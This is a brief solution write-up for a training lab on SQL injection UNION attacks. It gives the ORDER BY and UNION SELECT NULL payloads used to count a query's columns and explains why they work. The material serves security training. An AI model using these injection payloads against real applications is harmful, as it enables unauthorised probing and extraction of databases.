# Lab 3 — SQL Injection: SQL injection UNION attack, determining the number of columns returned by the query

**Level:** Apprentice | **Status:** Solved

## Payload

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--   (increment until an error appears)
```

Equivalently: ' UNION SELECT NULL,NULL,...-- , incrementing the NULL count until it stops erroring.

## Why it worked

`ORDER BY N` errors once `N` exceeds the real column count — the first error tells you exactly how many columns the underlying query returns.

## Extra context

**This is step 1 of every UNION attack** — you can't build a working `UNION SELECT` without first knowing the column count.

---

[← Lab 2](./lab-02.md) · [All SQL injection labs](./README.md) · [Lab 4 →](./lab-04.md)
